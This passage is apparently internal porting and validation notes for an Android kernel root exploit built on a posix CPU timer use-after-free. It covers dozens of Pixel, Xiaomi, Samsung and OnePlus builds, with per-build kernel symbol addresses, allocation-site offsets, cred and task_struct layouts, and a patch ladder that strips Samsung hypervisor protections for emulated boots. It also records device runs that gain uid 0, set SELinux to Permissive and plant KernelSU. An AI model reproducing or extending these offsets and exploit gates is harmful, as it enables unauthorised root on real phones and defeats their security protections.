| 5.15.194-…-ab15004895 | zephyr | pass | pass | pass | pass | pass | **blocked: no `POSIX_CPU_TIMERS_TASK_WORK`** |
| 6.1.138-…-ab13792638 | degas (Xiaomi 14T) | pass | pass | pass | pass | pass | pass |
| 6.1.138-…-ab14396278 | duchamp (K70E / X6 Pro), rothko | pass | pass | pass | pass | pass | pass |
| 6.1.157-…-g2b8d37d00a12-mi | aurora (Xiaomi 14 Ultra) | pass | pass | pass | pass | pass | pass |
| 6.1.157-…-g2de7246565ac-mi | zorn (K80 / F7 Pro) | pass | pass | pass | pass | pass | pass |
| 6.1.157-…-g5655d633b31a-mi | goku (MIX Fold 4) | pass | pass | pass | pass | pass | pass |
| 6.6.118-…-abogki551678766-4k | haotian (15 Pro), miro, xuanyuan | pass | pass | pass | pass | pass | pass |
| 6.6.118-…-ab15416827-4k | klimt (15T Pro) | pass | pass | pass | pass | pass | pass |
| 6.12.69-…-ab16271006-4k | athens (K100 Pro / F9 Pro), songyuan, warhol | pass | pass | pass | pass | pass | pass |
| 6.1.138-…-ab14529422 | flourite | pass | pass | pass | pass | pass | pass |
| 6.1.138-…-ab13911623 | lapis | pass | pass | pass | pass | pass | pass |
| 6.1.162-…-ab16261587 | tegu (Pixel 8/9) | pass | pass | pass | pass | pass | pass |
| 6.1.162-…-ab16261587-16k | tegu 16K | pass | pass | pass | pass | pass | pass |
| 6.1.172-…-ab16385437 | Pixel 6a-10a (15 devices) | pass | pass | pass | pass | pass | pass |
| 6.1.172-…-ab16385437-16k | Pixel 6a-10a 16K | pass | pass | pass | pass | pass | pass |
| 6.12.30-…-ab13847919-4k | charoite | pass | pass | pass | pass | pass | pass |
| 6.12.69-…-ab15889839-4k | spinel | pass | pass | pass | pass | pass | pass |
| 6.12.69-…-abogki558343811-4k | popsicle | pass | pass | pass | pass | pass | pass |
| 6.12.69-…-abogki561813157-4k | byron/pudding/nezha | pass | pass | pass | pass | pass | pass |
| 6.12.69-…-abogki537510563-4k | brussels | pass | pass | pass | pass | pass | pass |
| 6.12.69-…-ab16108597-4k | cubs (Pixel 11) | pass | pass | pass | pass | pass | pass |
| 6.12.81-…-ab16388316-4k | blazer (Pixel 10 Pro) | pass | pass | pass | pass | pass | pass |
| 6.12.81-…-ab16388316-16k | blazer 16K | pass | pass | pass | pass | pass | pass |
| 6.12.81-…-gf5369e7496cb-4k | cubs/grizzly/kodiak/yogi (Pixel 11) | pass | pass | pass | pass | pass | pass |
| 6.12.81-…-gf5369e7496cb-16k | Pixel 11 16K | pass | pass | pass | pass | pass | pass |
| 6.12.81-…-gda51e9e59a3c-4k | Pixel 11 (Dec) | pass | pass | pass | pass | pass | pass |
| 6.12.81-…-gda51e9e59a3c-16k | Pixel 11 16K (Dec) | pass | pass | pass | pass | pass | pass |
| 6.12.81-…-ge0dafbce8d5c-4k | Pixel 10 (Dec) | pass | pass | pass | pass | pass | pass |
| 6.12.81-…-ge0dafbce8d5c-16k | Pixel 10 16K (Dec) | pass | pass | pass | pass | pass | pass |
| 6.1.172-…-ab16614533 | Pixel 6a-10a (Dec) | pass | pass | pass | pass | pass | pass |
| 6.1.172-…-ab16614533-16k | Pixel 6a-10a 16K (Dec) | pass | pass | pass | pass | pass | pass |
| 6.1.172-…-ab16585500 | stallion (Dec) | pass | pass | pass | pass | pass | pass |
| 6.1.172-…-ab16585500-16k | stallion 16K (Dec) | pass | pass | pass | pass | pass | pass |
| 6.18.21-…-abogki555938958-4k | hongkong/madrid | pass | pass | pass | pass | pass | pass |
| 6.18.21-…-abogki565292102-4k | lhasa/yingtian | pass | pass | pass | pass | pass | pass |
| 6.6.118-…-ab15657065-4k | mist | pass | pass | pass | pass | pass | pass |
| 6.6.118-…-abogki536571621-4k | iolite | pass | pass | pass | pass | pass | pass |
| 6.6.118-…-abogki519650608-4k | dada | pass | pass | pass | pass | pass | pass |
| 6.6.118-…-ab16143355-4k | dada (OS4) | pass | pass | pass | pass | pass | pass |
| 6.6.118-…-ab15511674-4k | kunzite | pass | pass | pass | pass | pass | pass |
| 6.6.118-…-gc4127a25dcf3-ab15863337-4k | OnePlus 13 (CPH2653) | pass | pass | pass | pass | pass | pass |
| 6.6.127-…-ab16252310-4k | frankel (Pixel 10) | pass | pass | pass | pass | pass | pass |
| 6.12.58-…-ab15950084-4k | MagicPad 4 (YLE-W09) | pass | pass | pass | pass | pass | pass |
| samsung-a15xzh-5.15.189 | a15xzh (Galaxy A15 5G) | pass | pass | pass | pass | pass | **blocked: no `POSIX_CPU_TIMERS_TASK_WORK`** |
| samsung-s26fe-6.6.127 | s26fe (Galaxy S26 FE) | pass | pass | pass | pass | pass | pass |
| samsung-s25edge-6.6.127 | s25edge (Galaxy S25 Edge) | pass | pass | pass | pass | pass | pass |
| samsung-s23-5.15.197 | s23 (Galaxy S23) | pass | pass | pass | pass | pass | **blocked: no `POSIX_CPU_TIMERS_TASK_WORK`** |
| samsung-s23fe-5.10.240 | s23fe (Galaxy S23 FE) | pass | pass | pass | pass | pass | **blocked: no `POSIX_CPU_TIMERS_TASK_WORK`** |
| samsung-s26u-6.1.162 | s26u (Galaxy S24/S26 Ultra) | pass | pass | pass | n/a | n/a | n/a |
| samsung-s24fe-6.1.162 | s24fe (Galaxy S24 FE) | pass | pass | pass | pass | pass | pass |

(the two `n/a` rows for s26u are the provenance mismatch above; the
`maybe-dirty` confs report `kernel not in workspace` like the four OPPO/realme
imports.)

The four **blocked** cells (garnet, vermeer, zircon, zephyr) are the
`CONFIG_POSIX_CPU_TIMERS_TASK_WORK` group from the batch section above: the
key is absent from the extracted `IKCFG_ST` config, so the fired timer is
expired inline in tick/IRQ context and the exit path never dequeues the stale
node. Every plant reports `burst hit=1` (the page was reclaimed) followed by
`left child uid=2000` — the write never lands. zephyr is in the same group;
its old `pass` cell came from a 2026-11-07 **root** run, which predates the
uid-2000 rule and was never valid evidence. None of the four is a regression
and none is fixable from the conf; they stay unfilled and the device rows read
*unsupported by configuration*.

`samsung-s24fe` was ported after that sweep. It has its own factory `Image`
and passed every gate in a separate shim run (`logs/mass-s24fe.json`), which
brings the count to **21 of the 23 profiles with a workspace `Image`** — the
S24 FE section above records the run. The 6.12.81 Pixel 11 pair (4K + 16K)
was ported after that and also passed every gate
(`logs/mass-6.12.81-p11.json`), bringing it to **23 of the 25**. The December
2026 batch adds eight more (four new builds, 4K + 16K), all passing
(`logs/mass-dec26-*.json`).

That leaves **42 generic profiles with a workspace `Image`, every one of them
F7–F11 proven**: 33 in a `mass*.json` sweep and nine more with only a
`logs/<release>.f11-pass.log` transcript from the canonical-binary sweep
(athens, haotian, klimt, aurora, zorn, goku, degas, duchamp, magicpad-4). The
only four generic profiles with no `Image` are the imported OPPO/realme ones
listed above; the two `dirty/` confs are outside the generic set.

Re-run over the whole tree after the page-offset match and the runtime
`task_struct` size (179 profiles, `-j 4`): 84 pass every gate and 73 have no
workspace `Image`. The 22 that do not pass are the sets already accounted for
above — 19 Samsung Images that cannot boot unmodified (18 of the 19 have a
shim run proving their gates, and `samsung-s26u` is the provenance mismatch),
`6.1.145-…-V2571A` (its twin `PD2528` kernel also reports
`6.1.145-android14-11-maybe-dirty`, so the harness boots the wrong Image;
`--image …/PD2571-boot/kernel.raw` passes every gate), and three
`FAIL(panic)` cells (`6.12.58-…-abogki576129896`, `6.18.21-…-abogki565292102`,
which crash inside `rb_erase` from `posix_cpu_timers_exit` on one boot) that
pass on a clean retry. None of the 22 is a regression from these changes.

This run also supplies the F2 `slabinfo` item that a device was previously
needed for. The booted kernel reports, per profile, a
`posix_timers_cache` object size equal to `timer_alloc` at the conf's
`slab_order`, and a `task_struct` object size equal to `task_alloc_bytes`
once SLUB's alignment padding is taken into account. Two numbers needed
interpretation rather than a raw comparison:

- `task_alloc_bytes` is the *requested* size. SLUB rounds the object up to
  `s->align`, so cubs reports `0x1780` for a requested `0x1750` (alignment
  64). Everything else is already aligned and matches exactly.
- `slab_order` comes from the online CPU count via SLUB's `min_objects`
  heuristic, so the VM is booted with `slub_min_order=<conf slab_order>`
  rather than hoping `-smp` lands on the phone's value.

Five confs omit `page_size`/`slab_order`/`slab_size` and rely on the
documented `conf_defaults()` values; the harness applies the same defaults,
so they are complete profiles, not drafts. The four OPPO/realme confs above
are the only ones still without an image.

The OnePlus 13 profile was added after that sweep and passed every gate in
its own run (`logs/mass-oneplus13.json`). It is also the first profile whose
slab geometry was re-checked on a boot **without** `slub_min_order` (order
still 1 at `smp=4` and `smp=8`) and with a full no-hint F9/F11 replay.

A caveat on the F11 rate: the harness runs at `-j 2` on the 12-core build
host. Oversubscribing the vCPUs makes the spray burst miss its 15 s window
(`plant1 burst hit=0 after 15004ms`), and at the extreme it surfaces the
exploit's own `timerqueue_del` → `rb_next` race. Both reproduce at ~10 % under
heavy oversubscription and at 0/40 when the host is not oversubscribed, on
`spinel` as well as `brussels`, so they are pre-existing timing behaviour of
the exploit rather than anything a profile controls. The harness retries F11
once and records both outcomes in `f11_attempts`; the single retry in this
run was the tegu 16K profile, which then passed.

F2's `slabinfo` lines are now confirmed for every profile that has an image.
F12 and F13 stay pending because the QEMU initramfs has neither an SELinux
policy nor KernelSU; those two are the remaining gates that a device has to
supply.

### Re-audit under the uid-2000 rule (2026-11-28)

Everything in the earlier sweep sections above was produced before the
uid-2000 rule was adopted, so a bare `PASS` cell there is not evidence: only a
transcript or JSON that spells out `resuid=0/0/2000` proves the write primitive
landed from an unprivileged caller. Each profile was re-run with the canonical
binary (`b05a46ff…`) and the same `initramfs.cpio.gz`, and the result recorded
as `PASS(resuid=0/0/2000)`.

**36 of the 50 confs now carry auditable post-rule evidence.** The 14 that do
not split cleanly, with no unexplained gaps:

| group | confs | why |
|---|---|---|
| config-blocked 5.x | garnet (5.10.236), vermeer/zircon/zephyr (5.15.194), s23 (5.15.197), s23fe (5.10.240), a15xzh (5.15.189) | no `CONFIG_POSIX_CPU_TIMERS_TASK_WORK`; they pass F7–F10 and stop at F11 by design |
| no factory image | the two `maybe-dirty` confs, the four OPPO/realme imports | nothing to boot; one was derived from a device dump |
| provenance mismatch | s26u | `release_prefix` prefix-matches the S24 FE `Image`, whose build is not this profile's |

The seven config-blocked entries are one kernel-family property, not seven
incidents: arm64 only `select`s `HAVE_POSIX_CPU_TIMERS_TASK_WORK` from 6.1, so
**every 5.x arm64 profile in this tree is blocked and every 6.1+ one is not.**
Checking the `IKCFG_ST` blob of each Samsung factory `Image` extended the group
to `s23`, `s23fe` and `a15xzh`; their old `pass` cells came from pre-rule root
runs. `s23` re-run under the current harness reproduces the batch signature
verbatim (`pcp reclaim go (slab 8711 -> 4805, 23ms)`, `free_seen=1 burst hit=1`,
`reaping`, `write mode=zero`, then `[!] plant N left child uid=2000`).

Two 16K findings came out of this pass:

- **Do not raise the guest memory.** At `--mem 6144` all six plants on
  `tegu16k`, `p11-16k` and `blazer16k` logged `free_seen=0 burst hit=0`,
  because a larger guest removes the memory pressure that pushes the freed
  order-0 page out of the buddy allocator. At the default 3072 MB `tegu16k`
  and `p11-16k` pass in 20–35 s. Only `blazer16k` is genuinely tight, and its
  `invoked oom-killer` (`alloc_skb_with_frags` ← `unix_stream_sendmsg`) is a
  symptom of six failed plants, not the cause.
- **`ids` can report an uninitialised field.** `blazer16k` intermittently
  reports `page_free=1701669690` = `0x656d6b3a`. That value cannot come from
  the trace: `discover_page_types()` stores `u32(...) & 0xffff` and skips
  anything above 1024, so its high 16 bits being set proves it was never
  parsed. The actual defect is that `pairs[np].free_type` is never
  initialised — a pfn that got an alloc record but no matching free record
  inside the capture window keeps stack garbage there, and the selection loop
  accepts it because it only tests `!= alloc_type`. (`0x656d6b3a`'s low half
  reads as `":kme"`, which is why the value *looks* like a text fragment;
  that resemblance is a coincidence, not the mechanism.) The bad id leaves
  `scan_reclaim()` watching an event that never fires, which is what causes
  the six misses and, in turn, the OOM. `mass.py` now fails such a line
  instead of passing it, and prints the raw value (`FAIL(ids=334/1701669690
  uninit=0x656d6b3a)`) so the case is recognisable.

### Source fix for the uninitialised `free_type` (2026-11-28)

The defect above is a real bug in the exploit, not just a harness nuisance, so
it was fixed rather than worked around: `discover_page_types()` now sets
`pairs[np].free_type = 0` when it creates an entry
(`p7a/timer_p7a.c`, in the `if (np < 2048)` block). Two consequences of the
old code made the symptom worse than a bad print:

- the selection loop tests `alloc_type != free_type`, so leftover stack garbage
  was accepted as a free id and handed to `scan_reclaim()`;
- the free-record branch is `else if (!pairs[k].free_type)`, so once garbage
  was there a real free record for that pfn could never overwrite it — the
  pfn was permanently mis-typed for that boot.

**Rebuild and new canonical hash.** Building the fixed tree with the exact CI
recipe from the repo root produces
`cdd1e51e46582173fbaf09dff26602310e0da978ff13cd7aa7e8571918798da6`
(`p7a/timer_p7a`, installed as `initramfs/timer` by `mkinitramfs.sh`). The
same recipe on the unmodified source reproduces `b05a46ff…` exactly, which is
how the flags were validated; see `docs/building.md` for the two flags that
matter and the trap that the source path as typed is embedded in
`DW_AT_name`, so a build from `/tmp` cannot match even with identical flags.

**The three 16K profiles were re-run with it and all six gates passed on the
first attempt:**

| profile | F8 `ids` | F11 |
|---|---|---|
| tegu 16K | `a=263 f=261 n=1025` | `PASS(resuid=0/0/2000)` |
| Pixel 11 16K | `a=334 f=332 n=1025` | `PASS(resuid=0/0/2000)` |
| blazer 16K | `a=334 f=332 n=1027` | `PASS(resuid=0/0/2000)` |

`blazer16k` in particular needed no retry and reported a normal pair, where
before it failed F8 on three of four recorded runs. Fresh transcripts are
`logs/<release>.f11-pass.log` (28 Nov 05:48, ten minutes after the rebuild),
each showing `runhigh: uid=2000` and `child report … resuid=0/0/2000`.

The other 47 profiles were **not** re-run. The fix only changes what an unset
`free_type` holds, and a run that printed a valid pair almost certainly took
the real-free-record path (the test is `!pairs[k].free_type`, so the field was
zero when the record arrived) — though in principle stack garbage that happened
to land in 1..1024 would have passed the gate unnoticed, which is exactly the
kind of silent mis-read the fix removes. Either way the evidence is still tied
to `b05a46ff…`: re-run a profile before citing it against a release built from
`cdd1e51e…`. The F14 table's cells were recorded under the older hash.

### Unsupported profiles moved out of `conf/` (2026-11-28)

The seven config-blocked profiles were moved to `conf/cve-2026-98260/unsupported/` so they
cannot be mistaken for working ones:

- a default `mass.py` sweep now finds 43 profiles instead of 50 (the flag
  `--include-unsupported` restores the full set, for reproducing the block);
- `app/build.gradle` excludes the directory from `syncConfAssets` and
  `scripts/build.ps1` deletes it after the asset copy, so the APK no longer
  ships a profile that fails at plant 6;
- `conf/cve-2026-98260/unsupported/README.md` states the mechanism, the seven devices, and
  how to run one deliberately;
- `mkinitramfs.sh` still copies them into the QEMU initramfs, because a
  deliberate `--include-unsupported` run needs the conf inside the guest.

Nothing about the kernels changed: they still pass F7–F10 and still cannot
pass F11.

### What has been verified without a device

- Every conf parses, matches its own banner, and prints the expected
  `target=`/`kernel=`/`profile=`/`timer_site=` lines (`target` mode).
- A foreign banner against the same conf is rejected with
  `conf release mismatch` and no kernel access.
- All F6 invariants hold (`--selfcheck`), including the new
  `timer_node_off` rule, on every profile. This is what caught the
  `linear_min/linear_max` invariant being wrong in the first draft of the
  check: on arm64 the kernel image is mapped above the direct map, so
  `timer_site >= linear_max` is the correct assertion. The runtime only bounds
  the *voted base* with that range (`plant_base()` then maps the vote through
  `g_slide`), so the profiles were fine and the check was fixed.
- The aarch64 build is clean with the NDK (`-static -O2 -pthread -Wall`).
- The shipped aarch64 binary itself now runs: F7–F11 pass on all 18 profiles
  that have a factory Image, in `qemu-system-aarch64` at the profile's page
  size. That includes the four Redmi Note 15/17 standalone-payload variants
  and the first 16K boot. See the F14 section above for the per-profile
  table and the two boot parameters the harness has to derive.

### Known follow-ups

- `pudding` / `pandora` / `nezha` / `byron` reuse the upstream
  `…-abogki561813157` profile; they were checked to be the same payload rather
  than given their own confs.
- Running F7–F13 on one device per family would let the rows move from
  `verified in QEMU` to `tested`. This now includes the four Redmi Note 15/17
  standalone-payload variants (three 4G, plus the 5G `brussels`), whose
  profiles are derived and pass F7–F11 in QEMU but have not run on hardware.
- The QEMU harness cannot cover F12/F13: it has no SELinux policy and no
  KernelSU. F12 needs a device whose policy actually enforces, and F13 needs
  a working KSU installation for the matching `ksu_kmi`.
- Four confs are imported OPPO/realme profiles with no factory artifact in
  the workspace (`6.12.58-…-ab15213644-4k`,
  `6.12.69-…-g242e1a07f878-ab15865446-4k`,
  `6.6.118-…-g9bc34d5b0c79-abogki537459655-4k`,
  `6.6.66-…-abogki428889875-4k`). One was derived from a device dump, so
  there is no image to boot and the QEMU pass cannot reach them. Fetching
  the vendor `boot.img` would let them join the run.
- The dirty Meizu 21 Pro/22 confs have no factory artifacts in the workspace
  either. They now pass the F6 invariants (`validate_conf.py` applies
  `conf_defaults()` instead of demanding every field be written out), but
  there is no vmlinux to cross-check their symbols against, so their F2/F3
  rows remain unverified.
- Every Samsung kernel with a 6.1+ banner (17 of the 22 in the workspace) now
  has a boot-tested QEMU shim; see "Samsung 6.1+ QEMU boot coverage" below.
  F7–F11 still have to be run against them.

### Samsung 6.1+ QEMU boot coverage (2026-11-29)

All 22 Samsung Images in the port tree were reconverted with
`vmlinux-to-elf` and booted in `qemu-system-aarch64`. Of the 17 with a 6.1+
banner, one (S26 FE `abogkiS741BXXS3AZK1`) boots unmodified; the other 16 need
a shim derived from their own symbols. The factory Images stay byte-identical
(all 22 re-checked against `manifest.json`), and the bootable copies sit next
to their reconverted ELFs in the port tree, outside this repo.

The patch ladder is now five levels. Levels 1–4 are the previously documented
`_uh_call` → success, the two RKP `blr x8` allocator sites →
`bl early_pgtable_alloc`, `kdp_enable = 0` and skipping the DEFEX signed-rules
gate. **Level 5 is new:** the 6.1 Snapdragon builds keep a separate
hypervisor-owned vfsmount at `struct mount + 0x160`, whose fields the
hypervisor fills through `_uh_call` ids `0x8300_0211` (owner back-pointer at
`+0x40`), `0213` (`mnt_root`@0, `mnt_sb`@8), `0215` (`mnt_flags`@0x10) and
`0220` (`mnt_userns`@0x18). With those calls no-oped the object stays zeroed
and the boot dies in `vfs_create_mount` on the first `mnt_sb` load — the same
class of fault the 5.10/5.15 shims already emulated, but here the object is a
separate slab allocation rather than an inline one. Each helper is a thin
wrapper around the call, so replacing its `bl` with the equivalent store fixes
it without touching the arguments or epilogue.

Not every level is needed, and the minimum is per build: the Exynos 6.1
Images boot with level 4 alone, the Exynos 6.12 Images with level 3, and the
6.6 family with 1–4. The minimising driver boots the full set once, then
drops levels greedily while the kernel still reaches userspace, so a saved
shim carries only what its build requires. The per-image table, the
reproduction commands and the level-5 layout notes live outside this repo
(port tree); `SKILL.md` §9 and `docs/porting.md` step 5 carry the general
rules.

## 6.1.172 — Pixels 6a-10a, November 2026 (CP4A.261105.040)

### `6.1.172-android14-11-g8d0115b07367-ab16385437` (4K and 16K)

The November 2026 monthly ships one identical 6.1 kernel binary on all
fifteen 6.1 GKI Pixels (bluejay, panther, cheetah, lynx, shiba, husky,
akita, tokay, caiman, komodo, tegu, comet, felix, tangorpro, stallion) —
decompressed Image sha256 `5c1b01c87980ea45a3a03d6bdc85e442d6fec8a087a0dfba6d0618b7f1cc13bb`,
35,772,928 bytes. The kernel moved 6.1.162 -> 6.1.172 in this release, so
the old `6.1.162` profiles no longer match the running banner on an updated
device. Factory kernels were range-fetched straight out of the factory zips
(`timerroot-port/pixel/<codename>/`, `fetch_boot.py` there; the inner
`image-*.zip` is stored uncompressed, so `boot.img`/`kernel_16k` come out of
HTTP ranges without pulling the ~4-15 GB images). Artifacts and derivation
logs: `work/xi/tegu172-boot/` (4K from the tegu factory image, boot.img
sha256 `9c9a99fe3204b56e…`; 16K from the same zip's `kernel_16k`,
sha256 `184a9ba1dd675a46…`).

- **F1** `begin_new_exec` order (4K @ `0xffffffc0083a76c0`, 16K @
  `0xffffc000083a7470`): `exec_mmap` -> **`posix_cpu_timers_exit`** ->
  `exit_itimers` on both — VULNERABLE.
- **F3** `timer_site = 0xffffffc008192f9c` (16K `0xffffc000081930a8`),
  `bl kmem_cache_alloc` inside `do_timer_create`, `x0` fed by
  `posix_timers_cache` (`sitecheck.py`); `copy_process_low21 = 0xaba1c`
  (16K `0xab98c`) from the `dup_task_struct` `bl kmem_cache_alloc_node`
  return address.
- **F4** geometry unchanged from 6.1.162: `timer_alloc = 0x108` (BTF
  `k_itimer`), `cred_req = 0xb0` / `cred_alloc = 0xc0`, `task_alloc_bytes =
  0x12c0` (BTF `task_struct`), `task_cred_off = 0x838`. **Device correction
  (2026-11-16, lynx hardware):** the factory Image has no vendor extension,
  but the shipped firmware adds one — the Pixel cmdline carries
  `android_arch_task_struct_size=784`, so `dup_task_struct` asks for
  `0x12c0 + 0x310 = 0x15d0` (`bytes_req=5584` on the live
  `kmem:kmem_cache_alloc` trace, slabinfo `task_struct` object 5632, 5 objs /
  8-page slab). QEMU boots the Image without the parameter and still matches
  `0x12c0`, which is why F7-F11 passed here while the first device runs
  failed. The conf keeps the factory value; `scan_task_allocs` accepts both
  (`p7a/timer_p7a.c`, commit `711bf29`).
- **F5** symbols: `selinux_state = 0xffffffc00a27c848` (16K
  `0xffffc0000a366858`), `panic_on_warn = 0xffffffc00a02ac0c`, `root_user`,
  `init_user_ns`, `init_ucounts`, `init_groups` per the conf comments.
  `enforcing` at bit 0 of `selinux_state`, `avc_latest_notif_update.notif_lock`
  at `selinux_state - 8` on both builds. `blobsim2.py`: same registration
  order (`capability`, `selinux(0)`, `safesetid(0)`, `integrity`), only
  selinux carries a 24-byte cred blob -> `selinux_blob_off = 0x0` (the 16K
  kallsyms ELF drops the local `selinux_blob_sizes` symbol, so the 16K
  `blobsim2` run reports MISSING; the registration order and `CONFIG_LSM`
  string are identical to the 4K build that resolved it).
- **F6** `validate_conf.py`: 0 errors on both confs; the worst-case node
  spills into the retry path (documented, designed). `target` mode prints
  `target=lynx` with the right `timer_site`; a VM booted with the old
  `6.1.162` conf refuses before any kernel access
  (`conf release mismatch: conf=6.1.162… running=6.1.172…`).
- **F7-F11** all PASS on the first attempt for both page sizes
  (`work/qemu/logs/mass-6.1.172.json`, `mass-6.1.172-16k.json`): slabinfo
  cross-check (`posix_timers_cache` object 0x108 at order 1 4K / order 0
  16K, `task_struct` 0x12c0), F7 target, F8 ids (a=263 f=261), F9 probe
  (4096/4096), F10 leak (made=512 votes=512), F11 verify
  (`child report uid=0 euid=0 setuid(0)=0 resuid=0/0/0`).

  **Re-run 2026-11-28 with the uid-2000 harness and the canonical binary**
  (`logs/recheck-6172.json`): both page sizes pass every gate,
  `F11_verify=PASS(resuid=0/0/2000)`, `slabinfo` confirming order 1 / 0 and
  `task_struct 0x12c0`. The 11-16 transcript above is a **root** run and
  predates the uid-2000 rule (harness drop 2026-11-21 23:37), so the
  `resuid=0/0/0` in it proved nothing; this later run is the valid F11
  evidence for both confs.
- **F12-F13** need a device, as always. The `tested` hardware rows in
  `docs/supported-devices.md` still refer to the 6.1.162 build.

#### Device gate — lynx, CP4A.261105.040.A1 (2026-11-16)

The first device runs all failed at `[-] cred leak failed` with
`task_recs=0` (`recs=3`) on every attempt — shell mode still got uid 0, but
fake mode (and therefore the KSU plant) never found the child's
task_struct. Root cause: the firmware vendor extension above; the scan
demanded exactly `0x12c0` while the device records `0x15d0`.

After the fix (scanner accepts `+0x310`, rebuilt binary md5
`5ab631cd20b33991c8ae18e111d709a7`, bundled as the app asset):

- Boot shell stage: `root shell ready` ~3 min after
  `LOCKED_BOOT_COMPLETED` (BFU, before unlock — the boot channel path).
- KSU plant: first post-reboot attempt missed the burst twice
  (`fake_cred exhausted retries`), attempt 2 hit (`burst hit=1 after
  81ms`, `fake cred page pinned`), selinux zero planted on attempt 2, then
  the chain completed: `[fake] worker setuid(0)=0 resuid=0/0/0` ->
  `worker exit=0`.
- Result: `auto: KernelSU active: selinux=Permissive (after 1s)`;
  `su -c id` -> `uid=0(root) context=u:r:ksu:s0` (SukiSU Ultra manager);
  auto-root pref `enabled=true`. KSU was late-loaded (ksud), not
  userspace-installed, so `/data/adb/ksu` stays empty.
- Plant reliability on this boot remains marginal (1 hit of 3 fake_cred
  bursts plus 1 selinux miss) — the pcp-reclaim burst timing is the
  limiting factor, not the geometry; parked zombies from misses require a
  reboot before another run (SKILL hard rule).

#### Reclaim-burst timing fix (husky hardware report, 2026-11-22)

A husky run with the same kernel/profile showed the shell stage winning on
its first plant (`free at 85ms`, `burst hit=1 after 105ms`) while all three
`fake_cred` plants missed.  The two useful signatures in that log were
`free_seen=0 burst hit=0 after 15078ms` on two attempts (one of them after a
3843ms PCP slabinfo wait) and `free_seen=1 burst hit=0` with the full
162048-send budget spent on the third.

Both come from the same place in `run_plant()`: the parent did not read
`trace_pipe_raw` until `wait_zombie()` and the PCP slabinfo wait were over.
During those waits the rings wrap, so either the victim's `mm_page_free` is
lost (phase 2 waits its whole window and bursts after the page is gone) or
the reclaim `page_alloc` is lost (a successful reclaim is scored as a miss
and the zombie is never reaped).  The PCP slab drop was also only a
confirmation: phase 2 still waited for a traced `mm_page_free` that these
kernels need not emit.

`p7a/timer_p7a.c` now starts a `reclaim_watcher` thread at `trace_start()`
that drains all eight per-CPU rings continuously and keeps one ordered
`free_seen -> hit` state for the whole plant.  For `pcp_free=1` profiles the
slabinfo drop publishes `g_free_seen` itself, so the burst starts at the
confirmed free rather than 14s later; the poll interval went 200ms -> 20ms.
The final after-stop pass and the `free at` line are preserved.  Syntax
checked with `gcc -fsyntax-only`; hardware F15 re-run is still pending.

Two follow-ups from the same sweep, recorded in
`timerroot-port/pixel/KERNELS.md`:

- `mustang`/`rango` kernels are byte-identical to the already-ported
  `6.12.81-…-ab16388316` blazer kernel, so those rows move to
  `verified in QEMU`.
- The Pixel 11 series ships `6.12.81-…-gf5369e7496cb-ab16467452-4k` in this
  release (all four, byte-identical); ported below with its 16K sibling.

## 6.12.81 — Pixel 11 series, November 2026 (CP4A.261105.040.D1)

### `6.12.81-android16-6-gf5369e7496cb-ab16467452` (4K and 16K)

All four factory images (`cubs`, `grizzly`, `kodiak`, `yogi`) carry
byte-identical payloads for both page sizes. The 4K image is
`1b9514dd3e43a4a2d86f07787dc6334cea41d3918467316a62ab5e3596f4e4c3`
(42,441,216 bytes); the standalone `kernel_16k` decompresses to
`5687a0ba8af2b632a97f315d113a8cd62f2674567d2f5c8b07d0337f03cca1a5`
(42,355,200 bytes). Artifacts kept in `timerroot-port/pixel/<codename>/`
(`Image`, `kernel_16k`) and derived under
`timerroot-port/work/xi/cubs-nov-boot/` and `cubs16k-nov-boot/`.

- **F1** `begin_new_exec` still runs the vulnerable order:
  - 4K (`0xffffffc080324f58`): `exec_task_namespaces` (`+0x248`) ->
    `posix_cpu_timers_exit` (`0xffffffc0803251b4`) -> `exit_itimers`
    (`0xffffffc0803251c4`) — VULNERABLE.
  - 16K (`0xffffc00080472238`): `exec_mmap` (`+0x3d0`) ->
    `exec_task_namespaces` (`+0x3fc`) -> `posix_cpu_timers_exit`
    (`0xffffc00080472648`) -> `exit_itimers` (`0xffffc00080472658`) —
    VULNERABLE.
- **F2** factory artifacts:
  - `boot.img` sha256 `85e7580d5c5004b43eefd85917635972f18d1f0b6d5f1b7d20a577ba4feb6d0b`
  - 4K kernel member (LZ4) sha256 `0a26d7b816449c4eccd604a6c3a5c4da9dcffcbcea96118b21252205e1f9520d`
  - `kernel_16k` member (LZ4) sha256 `54c06983918b630f128a554f3dd01a3d6f8a81c9705601b0161c499ad1549ab8`
  - `vendor_boot.img` sha256 `57b561f4416742ef820399de167e65bc0270517210d079c043e281c5cc584444`;
    its vendor command line carries `android_arch_task_struct_size=784`.
  - Recovered `vmlinux.elf` + `BTF`: 4K
    `dffc4deca82d06eb3c3c11603dce25a0aa107bdd78e61ad21d753aad34c620c1` /
    `994bc27d0fe2a347a8f150b72b84e60f52f3066453842ed761387603d650208b`
    (132,813 kallsyms symbols); 16K
    `cfae5448a1193e5454fc6466c27968f61fc7da570c62c9ce73ef27a33ab3debb` /
    `1d1ee8b80a805b31f960a43fde5d7c2f1a4ff5503080eb6a529c905180147c56`.
- **F3** call sites, confirmed by dataflow (`sitecheck.py`) and disassembly:
  - 4K `timer_site = 0xffffffc0802c85d8`: `alloc_posix_timer+0x24`
    `bl kmem_cache_alloc_noprof` with `x0` from
    `[adrp 0xffffffc0828b2000, #0x4f0]` (`posix_timers_cache`). The
    second `bl` at `+0x98` (site `0xffffffc0802c864c`) is the alloc-tag
    profiling path.
  - 4K `copy_process_low21 = 0xc9d4c`: inlined `dup_task_struct`, first
    `bl kmem_cache_alloc_node_noprof` at `0xffffffc0800c9d48` with `x0`
    from `task_struct_cachep`; the later `bl` at `+0xe2c`
    (`site ...caa34`) is the alloc-tag path.
  - 16K `timer_site = 0xffffc000801f86d4`: `do_timer_create+0xa8` `bl`
    with `x0` from `posix_timers_cache`; the second `bl` at `+0x588`
    (`site ...8bb4`) is the alloc-tag path.
  - 16K `copy_process_low21 = 0xdfb48`: standalone `dup_task_struct`,
    `bl kmem_cache_alloc_node_noprof` at `+0x50` with `x0` from
    `task_struct_cachep`; the `+0x474` `bl` is the alloc-tag path.
- **F4** geometry from BTF: `k_itimer` `0x100` (`timer_node_off` stays
  `0x78`), `cred` `0xb8` (`cred_req 0xb8` -> `cred_alloc 0xc0`),
  `task_struct` `0x1440`, `task_cred_off 0x900`. The vendor extension
  `784` is set by the firmware, so `task_alloc_bytes = 0x1440 + 0x310 =
  0x1750` on both page sizes. Cred offsets are the 6.12 layout:
  uid `0x8`, euid `0x18`, caps `0x30`, security `0x80`, user `0x88`,
  user_ns `0x90`, ucounts `0x98`, group `0xa0`.
- **F5** six kallsyms symbols (4K / 16K):
  `selinux_state` `0xffffffc0828db9a8` / `0xffffc000828d99b8`;
